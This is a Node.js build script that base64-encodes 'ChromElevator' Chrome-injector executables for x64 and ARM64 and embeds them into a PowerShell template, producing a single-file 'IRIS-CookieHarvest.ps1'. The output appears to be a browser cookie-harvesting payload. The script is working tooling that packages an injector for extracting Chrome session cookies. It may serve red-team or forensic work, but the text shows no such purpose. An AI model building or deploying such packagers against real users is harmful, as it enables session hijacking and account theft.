// Build IRIS-CookieHarvest.ps1 by embedding the ChromElevator binaries.
// Run: node scripts/build-cookie-harvest-ps1.js
const fs = require("fs");
const os = require("os");
const path = require("path");
const crypto = require("crypto");

const root = path.resolve(__dirname, "..");
const templatePath = path.join(__dirname, "cookie-harvest-template.ps1");
const outPath = path.join(root, "IRIS-CookieHarvest.ps1");

function firstReadable(paths) {
  for (const p of paths) {
    try {
      const buf = fs.readFileSync(p);
      if (buf.length > 100000) return { path: p, buf };
    } catch {}
  }
  throw new Error("none readable: " + paths.join(", "));
}

const x64 = firstReadable([
  path.join(root, "vendor", "chromelevator", "chromelevator_x64.exe"),
  path.join(os.tmpdir(), "chrom-injector", "chromelevator_x64.exe")
]);
const arm64 = firstReadable([
  path.join(root, "vendor", "chromelevator", "chromelevator_arm64.exe"),
  path.join(os.tmpdir(), "chrom-injector", "chromelevator_arm64.exe")
]);

const wrap = (b64) => b64.replace(/(.{120})/g, "$1\n").trim();

let script = fs.readFileSync(templatePath, "utf8");
for (const token of ["@@X64@@", "@@ARM64@@"]) {
  if (!script.includes(token)) throw new Error("missing token " + token);
}
script = script.replace("@@X64@@", wrap(x64.buf.toString("base64")));
script = script.replace("@@ARM64@@", wrap(arm64.buf.toString("base64")));
if (script.includes("@@")) throw new Error("unreplaced token left in output");

fs.writeFileSync(outPath, script, "utf8");

const size = fs.statSync(outPath).size;
const sha = crypto.createHash("sha256").update(script).digest("hex");
console.log("WROTE", outPath);
console.log("SIZE", size, "bytes", (size / 1024 / 1024).toFixed(2), "MB");
console.log("SHA256", sha);
console.log("X64", x64.path, x64.buf.length, crypto.createHash("sha256").update(x64.buf).digest("hex"));
console.log("ARM64", arm64.path, arm64.buf.length, crypto.createHash("sha256").update(arm64.buf).digest("hex"));
